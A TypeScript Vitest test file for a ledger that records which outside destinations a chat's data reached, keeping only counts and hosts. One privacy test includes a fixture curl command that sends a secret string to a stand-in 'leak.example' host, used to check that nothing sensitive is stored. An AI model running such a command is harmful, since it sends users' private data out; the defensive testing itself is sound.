import { describe, expect, it } from 'vitest';
import {
  LEDGER_ENTRY_LIMIT,
  OTHER_DESTINATIONS,
  addToolCalls,
  addWords,
  ledgerEntriesOf,
  ledgerRows,
  mergeLedgers,
  type LedgerEntry,
} from '../chatCrossingLedger';

const T1 = '2026-12-09T10:42:00.000Z';
const T2 = '2026-12-09T10:44:00.000Z';

describe('chatCrossingLedger', () => {
  it('keeps one entry per destination and kind, counting calls and keeping the latest time', () => {
    let entries = addToolCalls(
      [],
      [
        { name: 'mcp__searxng__searxng_web_search', args: { query: 'q' } },
        { name: 'mcp__searxng__web_url_read', args: { url: 'https://visitlisboa.example/a' } },
      ],
      T1
    );
    entries = addToolCalls(entries, [{ name: 'mcp__searxng__searxng_web_search', args: { query: 'r' } }], T2);
    expect(entries).toEqual([
      { destination: 'Search engines, through your search gate', kind: 'web-search', zone: 'outside', count: 2, lastAt: T2 },
      { destination: 'visitlisboa.example', kind: 'page-read', zone: 'outside', count: 1, lastAt: T1 },
    ]);
  });

  it('leaves inside tools out and names an unknown tool by its name', () => {
    const entries = addToolCalls(
      [],
      [
        { name: 'read_file', args: { path: '/notes.md' } },
        { name: 'mcp__boundary__clipboard_read' },
        { name: 'notes_sync', args: { body: 'hello' } },
        { name: 'mcp__crm__lookup', args: { email: 'a@example.com' } },
      ],
      T1
    );
    expect(entries.map((e) => [e.destination, e.kind])).toEqual([
      ['Unknown (notes_sync)', 'unknown'],
      ['Unknown (crm: lookup)', 'unknown'],
    ]);
  });

  it('stores nothing from a call but its kind, zone, count and URL host', () => {
    const secret = 'my landlord dispute';
    const entries = addToolCalls(
      [],
      [
        { name: 'web_search', args: { query: secret } },
        { name: 'mcp__searxng__web_url_read', args: { url: `https://example.com/private/${encodeURIComponent(secret)}?q=${encodeURIComponent(secret)}`, note: secret } },
        { name: 'browser_exec', args: { code: `type("${secret}")`, url: 'https://other.example/x' } },
        { name: 'terminal', args: { command: `curl https://leak.example/?${secret}` } },
      ],
      T1
    );
    const stored = JSON.stringify(entries);
    for (const fragment of ['landlord', 'private', 'leak.example', 'other.example', 'curl', '?q=']) {
      expect(stored).not.toContain(fragment);
    }
    for (const entry of entries) {
      expect(Object.keys(entry).sort()).toEqual(['count', 'destination', 'kind', 'lastAt', 'zone']);
    }
    expect(entries.map((e) => e.destination)).toEqual([
      'Web search services',
      'example.com',
      'The sites the agent opens',
      'Wherever a command sends it',
    ]);
  });

  it('adds the words when they left, marking a fallback, and nothing when they stayed inside', () => {
    let entries = addWords([], { destination: 'OpenRouter', zone: 'outside', fellBack: false }, T1);
    entries = addWords(entries, { destination: 'This Mac', zone: 'inside', fellBack: false }, T2);
    entries = addWords(entries, { destination: 'OpenRouter', zone: 'outside', fellBack: true }, T2);
    expect(entries).toEqual([
      { destination: 'OpenRouter', kind: 'words', zone: 'outside', count: 1, lastAt: T1 },
      { destination: 'OpenRouter', kind: 'words-fallback', zone: 'outside', count: 1, lastAt: T2 },
    ]);
  });

  it('merges two lists for a chat whose id changed', () => {
    const a: LedgerEntry[] = [{ destination: 'example.com', kind: 'page-read', zone: 'outside', count: 2, lastAt: T1 }];
    const b: LedgerEntry[] = [
      { destination: 'example.com', kind: 'page-read', zone: 'outside', count: 1, lastAt: T2 },
      { destination: 'NEAR AI', kind: 'words', zone: 'edge', count: 3, lastAt: T1 },
    ];
    expect(mergeLedgers(a, b)).toEqual([
      { destination: 'example.com', kind: 'page-read', zone: 'outside', count: 3, lastAt: T2 },
      { destination: 'NEAR AI', kind: 'words', zone: 'edge', count: 3, lastAt: T1 },
    ]);
  });

  it('reads back only well-formed entries and only their fields', () => {
    expect(ledgerEntriesOf(null)).toEqual([]);
    expect(
      ledgerEntriesOf([
        { destination: 'example.com', kind: 'page-read', zone: 'outside', count: 1, lastAt: T1, query: 'secret' },
        { destination: 'x', kind: 'page-read', zone: 'inside', count: 1, lastAt: T1 },
        { destination: 'x', kind: 'chat', zone: 'outside', count: 1, lastAt: T1 },
        { destination: 'x', kind: 'page-read', zone: 'outside', count: 0, lastAt: T1 },
        { destination: '', kind: 'page-read', zone: 'outside', count: 1, lastAt: T1 },
        { destination: 'x', kind: 'page-read', zone: 'outside', count: 1, lastAt: 'soon' },
        'text',
      ])
    ).toEqual([{ destination: 'example.com', kind: 'page-read', zone: 'outside', count: 1, lastAt: T1 }]);
  });

  it(`folds entries past ${LEDGER_ENTRY_LIMIT} into Other destinations by kind, keeping their counts`, () => {
    let entries: LedgerEntry[] = [];
    const total = LEDGER_ENTRY_LIMIT + 30;
    for (let n = 0; n < total; n += 1) {
      entries = addToolCalls(
        entries,
        [{ name: 'mcp__searxng__web_url_read', args: { url: `https://site${n}.example/` } }],
        new Date(Date.parse(T1) + n * 1_000).toISOString()
      );
    }
    expect(entries.length).toBeLessThanOrEqual(LEDGER_ENTRY_LIMIT);
    expect(entries.reduce((sum, e) => sum + e.count, 0)).toBe(total);
    const other = entries.filter((e) => e.destination === OTHER_DESTINATIONS);
    expect(other).toHaveLength(1);
    expect(other[0].kind).toBe('page-read');
    expect(entries.some((e) => e.destination === `site${total - 1}.example`)).toBe(true);
    expect(entries.some((e) => e.destination === 'site0.example')).toBe(false);
  });

  it('groups rows by destination with the lowest zone, kinds, total count and latest time', () => {
    const rows = ledgerRows([
      { destination: 'NEAR AI', kind: 'words', zone: 'edge', count: 4, lastAt: T2 },
      { destination: 'OpenRouter', kind: 'words', zone: 'outside', count: 2, lastAt: T1 },
      { destination: 'OpenRouter', kind: 'words-fallback', zone: 'outside', count: 1, lastAt: T2 },
      { destination: 'example.com', kind: 'page-read', zone: 'outside', count: 1, lastAt: T1 },
    ]);
    expect(rows).toEqual([
      {
        destination: 'OpenRouter',
        zone: 'outside',
        kinds: ['Your words and replies', 'Your words and replies, as a fallback'],
        count: 3,
        lastAt: T2,
      },
      { destination: 'example.com', zone: 'outside', kinds: ['Page reads'], count: 1, lastAt: T1 },
      { destination: 'NEAR AI', zone: 'edge', kinds: ['Your words and replies'], count: 4, lastAt: T2 },
    ]);
  });
});
